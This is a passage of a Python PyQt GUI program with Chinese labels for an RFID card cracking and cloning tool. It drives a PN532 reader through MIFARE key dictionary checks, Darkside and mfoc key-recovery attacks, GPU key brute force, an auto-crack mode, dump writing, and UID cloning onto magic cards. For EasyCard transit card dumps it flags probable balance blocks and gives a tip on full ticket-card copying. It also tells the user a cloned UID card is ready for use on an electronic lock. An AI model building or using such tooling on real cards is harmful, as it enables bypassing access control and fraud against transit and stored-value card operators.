        rv = QGroupBox("REVG 官方協議（Chameleon ASCII 指令）——執行期間自動釋放 COM")
        rg = QGridLayout(rv)
        self.btn_rev_init = QPushButton("初始化（SETTING=9＋探測）")
        self.btn_rev_init.clicked.connect(self.act_rev_init)
        self.btn_rev_status = QPushButton("讀狀態")
        self.btn_rev_status.clicked.connect(self.act_rev_status)
        self.btn_rev_offline = QPushButton("OFFLINEREAD")
        self.btn_rev_offline.clicked.connect(self.act_rev_offline)
        self.btn_rev_identify = QPushButton("IDENTIFY")
        self.btn_rev_identify.clicked.connect(self.act_rev_identify)
        self.btn_rev_store = QPushButton("STORE（寫入 slot）")
        self.btn_rev_store.clicked.connect(self.act_rev_store)
        self.btn_rev_clear = QPushButton("PCRCLEAR（清本 slot 偵測）")
        self.btn_rev_clear.clicked.connect(self.act_rev_clear)
        self.btn_rev_clearall = QPushButton("PCRDETECTION=0（清全部偵測）")
        self.btn_rev_clearall.clicked.connect(self.act_rev_clear_all)
        self.btn_rev_det = QPushButton("⬇ 下載偵測記錄")
        self.btn_rev_det.clicked.connect(self.act_rev_det)
        self.btn_rev_uid = QPushButton("寫入 UID（UID=）")
        self.btn_rev_uid.clicked.connect(self.act_rev_uid)
        rg.addWidget(self.btn_rev_init, 0, 0); rg.addWidget(self.btn_rev_status, 0, 1)
        rg.addWidget(self.btn_rev_det, 0, 2)
        rg.addWidget(self.btn_rev_offline, 1, 0); rg.addWidget(self.btn_rev_identify, 1, 1)
        rg.addWidget(self.btn_rev_store, 1, 2)
        rg.addWidget(self.btn_rev_clear, 2, 0); rg.addWidget(self.btn_rev_clearall, 2, 1)
        rg.addWidget(self.btn_rev_uid, 2, 2)
        self.txt_rev_cmd = QLineEdit()
        self.txt_rev_cmd.setPlaceholderText("自由指令（例：HELP、CONFIG?、UID?、SETTING=3）")
        self.txt_rev_cmd.returnPressed.connect(self.act_rev_cmd)
        rg.addWidget(self.txt_rev_cmd, 3, 0, 1, 2)
        btn_rev_go = QPushButton("執行指令"); btn_rev_go.clicked.connect(self.act_rev_cmd)
        rg.addWidget(btn_rev_go, 3, 2)
        self.txt_rev_out = QPlainTextEdit()
        self.txt_rev_out.setReadOnly(True)
        self.txt_rev_out.setMaximumHeight(150)
        self.txt_rev_out.setFont(QFont("Consolas", 9))
        rg.addWidget(self.txt_rev_out, 4, 0, 1, 3)
        v.addWidget(rv)

        concl = QGroupBox("雙頻結論")
        cg = QVBoxLayout(concl)
        self.lbl_dual_concl = self._dim_label(
            "證據不足：LF（125 kHz）待機身實測；未確認前不宣稱整機雙頻可用")
        cg.addWidget(self.lbl_dual_concl)
        v.addWidget(concl)
        v.addStretch(1)

    # ---------- REVG 面板動作 ----------
    def _rev_device(self):
        device = self.combo_port.currentData()
        if not device:
            QMessageBox.warning(self, "裝置", "請先選擇序列埠")
        return device

    def act_rev(self, cmds, title, confirm=None):
        if self.worker and self.worker.isRunning():
            QMessageBox.information(self, "忙碌", "目前有操作進行中"); return
        device = self._rev_device()
        if not device: return
        if confirm:
            ret = QMessageBox.question(self, title, confirm + "\n\n確定執行？")
            if ret != QMessageBox.Yes: return
        self._close_port_for_engine()
        self._run("revcmd", device=device, cmds=cmds)

    def act_rev_init(self):
        self.act_rev(["SETTING=9", "PCRPANDA?"], "REVG 初始化")

    def act_rev_status(self):
        self.act_rev(["CONFIG?", "UID?", "UIDSIZE?", "MEMSIZE?", "SETTING?",
                      "groups?", "GDMMODE?", "RSSI?"], "REVG 狀態")

    def act_rev_offline(self):
        self.act_rev(["OFFLINEREAD"], "OFFLINEREAD")

    def act_rev_identify(self):
        self.act_rev(["IDENTIFY"], "IDENTIFY")

    def act_rev_store(self):
        self.act_rev(["STORE"], "STORE",
                     confirm="STORE 會把 currently-active slot 的設定寫入卡片。")

    def act_rev_clear(self):
        self.act_rev(["PCRCLEAR"], "PCRCLEAR",
                     confirm="PCRCLEAR 清除 currently-active slot 的偵測記錄（不動卡片資料）。")

    def act_rev_clear_all(self):
        self.act_rev(["PCRDETECTION=0"], "清除全部偵測記錄",
                     confirm="PCRDETECTION=0 清除全部 slot 的偵測記錄。")

    def act_rev_uid(self):
        txt, ok = QInputDialog.getText(self, "寫入 UID", "8 個 hex 字元（例：4A39BA67）：")
        if not ok: return
        uid = txt.strip().replace(" ", "").upper()
        if not uid or len(uid) % 2 or any(c not in "0123456789ABCDEF" for c in uid):
            QMessageBox.warning(self, "參數", "UID 格式錯誤（需偶數個 hex 字元）"); return
        self.act_rev([f"UID={uid}"], f"UID={uid}")

    def act_rev_cmd(self):
        c = self.txt_rev_cmd.text().strip()
        if not c:
            QMessageBox.information(self, "REVG", "請輸入指令（例：HELP、CONFIG?、UID?）"); return
        self.act_rev([c], f"REVG 指令：{c}")

    def act_rev_det(self):
        if self.worker and self.worker.isRunning():
            QMessageBox.information(self, "忙碌", "目前有操作進行中"); return
        device = self._rev_device()
        if not device: return
        self._close_port_for_engine()
        self._run("revdet", device=device)

    def act_dual_hf(self):
        if not self.pn532 or not self.pn532.is_open:
            QMessageBox.information(self, "雙頻檢測", "請先在「卡片讀寫」頁連接讀卡機")
            return
        fw = self.pn532.firmware_version()
        if fw:
            sup = fw.get("support", 0)
            self.lbl_hf_state.setText("● 控制器正常回應"); self.lbl_hf_state.setObjectName("ok")
            self.lbl_hf_detail.setText(
                f"PN532 v{fw['ver']}，IC=0x{fw['ic']:02X}，support=0x{sup:02X}"
                "（ISO14443A/B、ISO18092；僅 13.56 MHz，不含低頻資訊）")
            self.log(f"雙頻檢測 HF：PN532 v{fw['ver']} support=0x{sup:02X}")
        else:
            self.lbl_hf_state.setText("無回應"); self.lbl_hf_state.setObjectName("dim")
            self.log("雙頻檢測 HF：控制器無回應")
        self._style(self.lbl_hf_state)
        self._refresh_dual_concl()

    def act_dual_lf_read(self):
        if not self.pn532 or not self.pn532.is_open:
            QMessageBox.information(self, "雙頻檢測", "請先在「卡片讀寫」頁連接讀卡機")
            return
        self.lbl_lf_state.setText("讀取中…"); self.lbl_lf_state.setObjectName("dim"); self._style(self.lbl_lf_state)
        res = self.pn532.read_id_card()
        if res is None:
            self.lbl_lf_state.setText("未連線"); self.lbl_lf_state.setObjectName("dim")
            self.log("雙頻檢測 LF：未連線"); self._style(self.lbl_lf_state); return
        fc = res["freq_code"]
        if res["ok"]:
            self.lbl_lf_state.setText(f"● 偵測到卡：{res['freq_label']}（0x{fc:02X}）")
            self.lbl_lf_state.setObjectName("ok")
            uid = res["uid"].hex().upper() if res["uid"] else "(全零)"
            self.lbl_lf_detail.setText(
                f"頻率碼 0x{fc:02X} = {res['freq_label']}；卡號 {res['card_no']}（10 進位）；UID {uid}")
            self.log(f"雙頻檢測 LF 成功：{res['freq_label']} 卡號={res['card_no']} UID={uid}")
        else:
            self.lbl_lf_state.setText("○ 未偵測到卡（頻率與卡號皆 0）")
            self.lbl_lf_state.setObjectName("dim")
            self.lbl_lf_detail.setText(
                "回應幀無頻率碼且 UID 全零——請確認天線上有 125 kHz 測試標籤（非門禁卡）")
            self.log(f"雙頻檢測 LF：未偵測到卡 raw={res['raw'].hex().upper()}")
        self._style(self.lbl_lf_state)
        self._refresh_dual_concl()

    def _refresh_dual_concl(self):
        hf_ok = self.lbl_hf_state.objectName() == "ok"
        lf_ok = self.lbl_lf_state.objectName() == "ok"
        if hf_ok and lf_ok:
            self.lbl_dual_concl.setText("雙頻已驗證：13.56 MHz 與 125 kHz 皆實測通過"); self.lbl_dual_concl.setObjectName("ok")
        elif lf_ok:
            self.lbl_dual_concl.setText("低頻已實測通過（讀到 125 kHz 卡）；高頻尚未在本頁查詢"); self.lbl_dual_concl.setObjectName("dim")
        else:
            self.lbl_dual_concl.setText(
                "證據不足：LF 已可經 COM3 實測，但天線上未偵測到卡；"
                "請放置 125 kHz 測試標籤後再按「實測低頻讀取」")
            self.lbl_dual_concl.setObjectName("dim")
        self._style(self.lbl_dual_concl)

    # ---------- 連接 ----------
    def refresh_ports(self):
        import serial.tools.list_ports
        self.combo_port.clear()
        for p in serial.tools.list_ports.comports():
            self.combo_port.addItem(f"{p.device}", p.device)
        if self.combo_port.count() == 0:
            self.combo_port.addItem("（無序列埠）", None)

    def toggle_connect(self):
        if self.pn532 and self.pn532.is_open:
            self.pn532.close(); self.pn532 = None; self.card = None
            self.lbl_dev.setText("未連接"); self.lbl_dev.setObjectName("dim")
            self._style(self.lbl_dev)
            self.btn_connect.setText("連接")
            self._set_op_buttons(False)
            self.log("已斷開連接")
            return
        port = self.combo_port.currentData()
        if not port:
            QMessageBox.warning(self, "連接", "請選擇序列埠")
            return
        self.pn532 = PN532(port, 115200)
        try:
            self.pn532.open()
        except PN532Error as e:
            QMessageBox.critical(self, "連接失敗", str(e)); return
        fw = self.pn532.firmware_version()
        self.card = MifareCard(self.pn532)
        txt = f"PN532 v{fw['ver']}" if fw else "已連接"
        self.lbl_dev.setText("● " + txt); self.lbl_dev.setObjectName("ok")
        self._style(self.lbl_dev)
        self.btn_connect.setText("斷開")
        self._set_op_buttons(True)
        self.log(f"已連接 {port} — {txt}")
        self.act_detect()

    # ---------- 操作 ----------
    def act_detect(self):
        self._run("detect")

    def act_checkkeys(self, full=True):
        """full=True 用完整字典（含 keys.dic）；False 只用核心金鑰（快速）"""
        if not self.card or not self.card.uid:
            QMessageBox.information(self, "金鑰檢查", "請先偵測卡片")
            return
        if full:
            extra = load_dictionary(DICT_FILE)
            if extra:
                self.log(f"已載入使用者字典 {DICT_FILE}（{len(extra)} 組）")
        else:
            extra = None
        keys = build_keyset(extra_dict=extra, uid=self.card.uid)
        self.log(f"金鑰檢查（{'完整字典' if full else '快速核心'}）：{len(keys)} 組")
        self._run("checkkeys", keys=keys, stop_flag=threading.Event())

    def act_read(self):
        if not self.card or not self.card.uid:
            QMessageBox.information(self, "讀取", "請先偵測卡片")
            return
        if self.is_ultra:
            ultra = UltralightCard(self.pn532)
            ultra.tg, ultra.uid, ultra.atqa, ultra.sak = (
                self.card.tg, self.card.uid, self.card.atqa, self.card.sak)
            self._run("readultra", ultra=ultra)
            return
        if not self.keys_found:
            self.log("尚無金鑰資訊，先以預設金鑰嘗試…")
            self.keys_found = {s: {"A": bytes.fromhex("FFFFFFFFFFFF"),
                                   "B": bytes.fromhex("FFFFFFFFFFFF")}
                               for s in range(self.card.geometry[0])}
        self._run("read", keys_found=self.keys_found, stop_flag=threading.Event())

    def act_save(self):
        if not self.dump:
            QMessageBox.information(self, "儲存", "尚未讀取卡片資料")
            return
        uid = self.card.uid.hex().upper() if self.card and self.card.uid else "card"
        path, _ = QFileDialog.getSaveFileName(self, "儲存 Dump", os.path.join(APP_DIR, f"card_{uid}.dump"),
                                              "Dump 檔 (*.dump);;所有檔案 (*)")
        if not path: return
        with open(path, "wb") as f: f.write(self.dump)
        if self.keys_found:
            kp = os.path.splitext(path)[0] + ".keys.json"
            with open(kp, "w", encoding="utf-8") as f:
                json.dump({str(s): {"A": (v["A"].hex() if v["A"] else None),
                                    "B": (v["B"].hex() if v["B"] else None)}
                           for s, v in self.keys_found.items()}, f, indent=1)
            self.log(f"金鑰已存至 {kp}")
        self.dump_path = path
        self.log(f"✔ 已儲存 {path}（{len(self.dump)} bytes）")

    def act_load(self):
        path, _ = QFileDialog.getOpenFileName(self, "載入 Dump", APP_DIR,
                                              "Dump 檔 (*.dump *.bin);;所有檔案 (*)")
        if not path: return
        with open(path, "rb") as f: data = f.read()
        UL_SIZES = {20*4, 41*4, 45*4, 135*4, 231*4}      # Ultralight/NTAG 全家族
        if len(data) % 16 != 0 and len(data) not in UL_SIZES:
            QMessageBox.warning(self, "載入",
                f"檔案大小 {len(data)} 不符合標準 dump\n（MIFARE: 1024/4096/320；NTAG/UL: 80/164/180/540/924）")
            return
        self.dump = data
        self.dump_path = path
        self.keys_found = {}
        self.is_ultra = (len(data) % 16 != 0)
        kp = os.path.splitext(path)[0] + ".keys.json"
        if os.path.exists(kp):
            with open(kp, "r", encoding="utf-8") as f:
                raw = json.load(f)
            self.keys_found = {int(s): {"A": bytes.fromhex(v["A"]) if v["A"] else None,
                                        "B": bytes.fromhex(v["B"]) if v["B"] else None}
                               for s, v in raw.items()}
            self.log(f"已載入伴隨金鑰檔 {kp}")
        self.log(f"✔ 已載入 {path}（{len(data)} bytes）")
        self._refresh_table_from_keys()
        self._render_hex()
        self._fill_table()

    def act_write(self):
        if not self.dump:
            QMessageBox.information(self, "寫入", "請先讀取或載入 Dump")
            return
        if not self.card or not self.card.uid:
            QMessageBox.information(self, "寫入", "請先偵測目標卡片（放空白卡）")
            return
        if self.is_ultra:
            if len(self.dump) % 4 != 0:
                QMessageBox.warning(self, "寫入", "Ultralight dump 大小必須為 4 的倍數"); return
            ultra = UltralightCard(self.pn532)
            ultra.tg, ultra.uid, ultra.atqa, ultra.sak = (
                self.card.tg, self.card.uid, self.card.atqa, self.card.sak)
            skip_uid = not self.chk_uid.isChecked()
            msg = ("即將把資料寫入 NTAG/Ultralight。\n"
                   + ("包含 UID 頁 0-2（僅魔術 NTAG 可成功）。\n" if not skip_uid
                      else "頁 0-2（UID/內部/CC）將跳過。\n")
                   + f"共 {len(self.dump)//4} 頁。\n\n確定繼續？")
            if QMessageBox.question(self, "確認寫入", msg) != QMessageBox.Yes:
                return
            self._run("writeultra", ultra=ultra, dump=self.dump,
                      skip_uid=skip_uid, stop_flag=threading.Event())
            return
        if not self.keys_found:
            QMessageBox.warning(self, "寫入",
                "缺少來源卡金鑰資訊。\n請先用「載入 Dump」選取伴隨的 .keys.json，")
            return
        uid = self.card.uid.hex().upper()
        inc0 = self.chk_uid.isChecked()
        msg = (f"即將把 Dump 寫入目標卡\n\n"
               f"目標卡 UID：{uid}\n"
               f"寫入 UID 塊：{'是（魔術卡）' if inc0 else '否'}\n\n"
               f"⚠ 警告：寫入會覆蓋目標卡資料；\n"
               f"若尾塊（金鑰/存取控制）內容錯誤，卡片可能永久鎖死。\n\n確定繼續？")
        if QMessageBox.question(self, "確認寫入", msg) != QMessageBox.Yes:
            return
        self._run("write", dump=self.dump, keys_found=self.keys_found,
                  include_block0=inc0, stop_flag=threading.Event())

    # ---------- 工作執行 ----------
    def _run(self, kind, **ctx):
        if self.worker and self.worker.isRunning():
            QMessageBox.information(self, "忙碌", "目前有操作進行中")
            return
        self.stop_flag = ctx.get("stop_flag")
        ctx["card"] = self.card
        self.worker = Worker(kind, ctx)
        self.worker.message.connect(self.on_worker_message)
        self.worker.progress.connect(self.on_progress)
        self.worker.result.connect(self.on_result)
        self._set_op_buttons(False, running=True)
        self.bar.setRange(0, 0)   # 忙碌指示
        self.worker.start()

    def on_worker_message(self, msg):
        """引擎類工作輸出同時顯示在引擎分頁"""
        try:
            if self.worker is not None:
                k = self.worker.kind
                if k in ("eng_darkside", "eng_nested"):
                    self.txt_eng_out.append(msg)
                elif k in ("revcmd", "revdet"):
                    self.txt_rev_out.appendPlainText(msg)
                elif k == "vendorcmd":
                    self.txt_vendor_out.append(msg)
        except Exception:
            pass
        self.log(msg)

    def on_progress(self, done, total, msg):
        gpu = self.worker is not None and self.worker.kind in ("gpubrute", "gpuverify")
        bar = self.bar_gpu if gpu else self.bar
        bar.setRange(0, max(total, 1)); bar.setValue(done)
        bar.setFormat(f"{msg}  {done}/{total}")

    def on_result(self, kind, payload):
        self.bar.setRange(0, 1); self.bar.setValue(1); self.bar.setFormat("")
        self._set_op_buttons(True)
        if kind == "detect":
            if payload is None:
                self.log("✘ 未偵測到卡片")
                self.lbl_uid.setText("—"); self.lbl_type.setText("—")
                return
            self.lbl_uid.setText(payload["uid"].hex().upper())
            self.lbl_type.setText(payload["type"])
            self.lbl_atqa.setText(f"ATQA {payload['atqa'].hex(' ').upper()}")
            self.lbl_sak.setText(f"SAK 0x{payload['sak']:02X}")
            self.lbl_geo.setText(f"{payload['sectors']} 扇區 / {payload['blocks']} 區塊")
            self.last_sak = payload["sak"]
            self.last_atqa = bytes(payload["atqa"])
            self.txt_srcuid.setText(payload["uid"].hex().upper())
            self.keys_found = {}
            self.is_ultra = (payload["sak"] == 0x00)
            if self.is_ultra:
                self.table.setRowCount(0)
                self.log("偵測到 NTAG/Ultralight 卡（無 Crypto1 金鑰，直接讀寫頁資料）")
                self._render_hex()
                return
            self._init_table(payload["sectors"])
            self._render_hex()
            if payload["sak"] in (0x08, 0x18, 0x09):
                self.act_checkkeys(full=False)    # 偵測後自動快掃（核心金鑰，數秒）
        elif kind == "keys":
            self.keys_found = payload
            self._fill_table()
        elif kind == "dump":
            self.dump = payload["dump"]
            self._render_hex()
            self.log("讀取完成，可用「儲存 Dump」保存")
        elif kind == "enginekeys":
            sec = payload.get("sector"); keys = payload.get("keys", [])
            if keys:
                self.log(f"Darkside 找到金鑰: {', '.join(keys)}")
                if sec is not None:
                    self.keys_found.setdefault(int(sec), {"A": None, "B": None})
                    if self.keys_found[int(sec)]["A"] is None:
                        self.keys_found[int(sec)]["A"] = bytes.fromhex(keys[0])
                    self._fill_table()
            else:
                self.log("Darkside 未取得金鑰（卡片可能為強化卡或攻擊未成功）")
            self._reconnect_after_engine()
        elif kind == "enginedump":
            outdump = payload.get("outdump")
            if os.path.exists(outdump):
                with open(outdump, "rb") as f:
                    self.dump = f.read()
                self.keys_found = keys_from_dump(self.dump)
                self._fill_table(); self._render_hex()
                self.log(f"mfoc 完成：完整 dump 已載入（{len(self.dump)} bytes），金鑰已還原至扇區表")
                label = payload.get("label")
                if label:
                    found_vb = []
                    sc = {1024: 16, 4096: 40}.get(len(self.dump), 16)
                    for s in range(sc):
                        fb = sector_first_block(s)
                        for i in range(sector_block_count(s) - 1):
                            b = fb + i
                            v = decode_value_block(self.dump[b*16:(b+1)*16])
                            if v is not None:
                                found_vb.append((b, s, v))
                    if found_vb:
                        self.log(f"[{label}] 偵測到價值塊：")
                        for b, s, v in found_vb:
                            tag = "  ← 可能為餘額" if s == 2 else ""
                            self.log(f"  塊 {b}（扇區 {s}）: 數值 = {v}{tag}")
                    else:
                        self.log(f"[{label}] 未發現標準價值塊（資料可能為自訂格式）")
                if label == "悠遊卡":
                    self.log("提示：家門鎖只需 UID → 用「UID 複製」；完整票卡複製需 CUID 空白卡。")
                try:
                    uid_hex = self.card.uid.hex().upper() if (self.card and self.card.uid) else "card"
                    out2 = os.path.join(APP_DIR, f"card_{uid_hex}.dump")
                    with open(out2, "wb") as f:
                        f.write(self.dump)
                    kp = os.path.splitext(out2)[0] + ".keys.json"
                    with open(kp, "w", encoding="utf-8") as f:
                        json.dump({str(s): {"A": (v["A"].hex() if v["A"] else None),
                                            "B": (v["B"].hex() if v["B"] else None)}
                                   for s, v in self.keys_found.items()}, f, indent=1)
                    self.log(f"已另存 {out2} 與金鑰檔 {kp}")
                except Exception as e:
                    self.log(f"另存 dump 失敗: {e}")
            else:
                self.log("mfoc 未產生 dump（攻擊未成功——確認已知金鑰正確、卡片在感應區）")
            self._reconnect_after_engine()
        elif kind == "vendorcmd":
            outdump = payload.get("outdump")
            label = payload.get("label", "mfoc")
            if outdump and os.path.exists(outdump) and os.path.getsize(outdump) > 0:
                with open(outdump, "rb") as f:
                    self.dump = f.read()
                self.keys_found = keys_from_dump(self.dump)
                self._fill_table(); self._render_hex()
                self.log(f"[官方指令] 輸出 dump 已載入（{len(self.dump)} bytes），金鑰已還原至扇區表")
            else:
                self.log("[官方指令] 執行結束（無 dump 輸出屬正常——寫入類指令不產生 dump）")
            self._reconnect_after_engine()
        elif kind == "revcmd":
            self.txt_rev_out.setPlainText(payload.get("text") or "（無輸出）")
            self.log(f"[REVG] {' / '.join(payload.get('cmds') or [])} 完成")
            self._reconnect_after_engine()
        elif kind == "revdet":
            if payload.get("report"):
                self.txt_rev_out.setPlainText(payload["report"])
                self.log(f"[REVG] {payload['msg']}，已存 {payload.get('saved')}")
            else:
                self.txt_rev_out.setPlainText(f"✘ {payload.get('msg')}")
                self.log(f"[REVG] ✘ {payload.get('msg')}")
            self._reconnect_after_engine()
        elif kind == "autopwn":
            status = payload.get("status")
            if status == "stopped":
                self.log("全自動破解：已停止")
            else:
                self.log("全自動破解：結束（詳情見上方訊息）")
            self._reconnect_after_engine()
        elif kind == "error":
            self.log(f"✘ 操作錯誤: {payload}")
        elif kind == "write":
            pass
        elif kind == "uidclone":
            self.log(f"UID 複製成功：{payload}")
            QMessageBox.information(self, "UID 複製",
                f"完成！UID {payload} 已寫入魔術卡並驗證。\n"
                "把卡片移開再重新感應即套用新 UID，可以拿去電子鎖測試了。")
        elif kind == "gpukeys":
            self.bar_gpu.setRange(0, 1); self.bar_gpu.setValue(1); self.bar_gpu.setFormat("")
            if payload:
                lines = [f"{k:012X}" for k in payload]
                self.txt_gpuresult.setPlainText("\n".join(lines))
                self.log(f"GPU 搜尋命中 {len(payload)} 筆金鑰")
                QMessageBox.information(self, "GPU 搜尋",
                                        f"命中 {len(payload)} 筆金鑰！\n" + "\n".join(lines[:8]))
            else:
                self.txt_gpuresult.setPlainText("（無命中）")
                self.log("GPU 搜尋完成：無命中")

    # ---------- 表格 / 檢視 ----------
    def _init_table(self, sectors):
        self.table.setRowCount(sectors)
        for s in range(sectors):
            self.table.setItem(s, 0, QTableWidgetItem(str(s)))
            for c in (1, 2, 3):
                self.table.setItem(s, c, QTableWidgetItem("—"))

    def _fill_table(self):
        if not self.keys_found: return
        sc = max(int(k) for k in self.keys_found) + 1
        if self.table.rowCount() != sc:
            self._init_table(sc)
        for s in range(sc):
            v = self.keys_found.get(s, {"A": None, "B": None})
            ka = v["A"].hex().upper() if v["A"] else None
            kb = v["B"].hex().upper() if v["B"] else None
            self._cell(s, 1, ka or "（未知）", QColor("#6fd08c") if ka else QColor("#ff7a6b"))
            self._cell(s, 2, kb or "（未知）", QColor("#6fd08c") if kb else QColor("#ff7a6b"))
            state = "可讀" if (ka or kb) else "鎖定"
            color = QColor("#6fd08c") if (ka or kb) else QColor("#ff7a6b")
            self._cell(s, 3, state, color)

    def _cell(self, row, col, text, color=None):
        it = QTableWidgetItem(text)
        if color: it.setForeground(color)
        self.table.setItem(row, col, it)

    def _refresh_table_from_keys(self):
        self._fill_table()

    def on_sector_select(self):
        self._render_hex()

    def _render_hex(self):
        if not self.dump:
            self.hexview.setPlainText("（尚無資料）"); return
        if getattr(self, "is_ultra", False):
            lines = [f"NTAG/Ultralight 共 {len(self.dump)//4} 頁", ""]
            for pg in range(len(self.dump) // 4):
                d = self.dump[pg*4:(pg+1)*4]
                tag = "  ← UID/內部" if pg < 2 else ("  ← CC" if pg == 3 else "")
                lines.append(f"頁 {pg:3d} : {d.hex(' ')}{tag}")
            self.hexview.setPlainText("\n".join(lines)); return
        row = self.table.currentRow()
        if row < 0:
            self.hexview.setPlainText(self._full_hex()); return
        fb = sector_first_block(row)
        n = sector_block_count(row)
        lines = [f"扇區 {row}  （塊 {fb}-{fb+n-1}）", ""]
        for i in range(n):
            b = fb + i
            d = self.dump[b*16:(b+1)*16]
            asc = "".join(chr(c) if 32 <= c < 127 else "." for c in d)
            tag = "  ← 尾塊" if i == n-1 else ""
            lines.append(f"塊 {b:3d} : {d.hex(' ')}  |{asc}|{tag}")
        self.hexview.setPlainText("\n".join(lines))

    def _full_hex(self):
        out = []
        sc, bc = card_geometry(self.card.sak if self.card else 0x08)
        for s in range(sc):
            fb = sector_first_block(s); n = sector_block_count(s)
            for i in range(n):
                b = fb + i
                d = self.dump[b*16:(b+1)*16]
                asc = "".join(chr(c) if 32 <= c < 127 else "." for c in d)
                out.append(f"{b:3d} : {d.hex(' ')}  |{asc}|")
            out.append("")
        return "\n".join(out)

    # ---------- 其他 ----------
    def _style(self, w):
        w.style().unpolish(w); w.style().polish(w)

    def _set_op_buttons(self, enabled, running=False):
        for b in (self.btn_detect, self.btn_keys, self.btn_read,
                  self.btn_save, self.btn_load, self.btn_write):
            b.setEnabled(enabled)
        self.btn_gpu_start.setEnabled(enabled)
        self.btn_connect.setEnabled(True)

    def log(self, msg):
        self.logview.append(f"[{time.strftime('%H:%M:%S')}] {msg}")

    def closeEvent(self, ev):
        if self.worker and self.worker.isRunning():
            self.worker.wait(3000)
        if self.pn532: self.pn532.close()
        ev.accept()


def main():
    app = QApplication(sys.argv)
    app.setStyleSheet(QSS)
    f = QFont("Microsoft JhengHei UI", 10)
    app.setFont(f)
    pal = app.palette()
    pal.setColor(QPalette.PlaceholderText, QColor("#8a94a0"))
    app.setPalette(pal)
    w = MainWindow()
    w.show()
    sys.exit(app.exec())

if __name__ == "__main__":
    main()
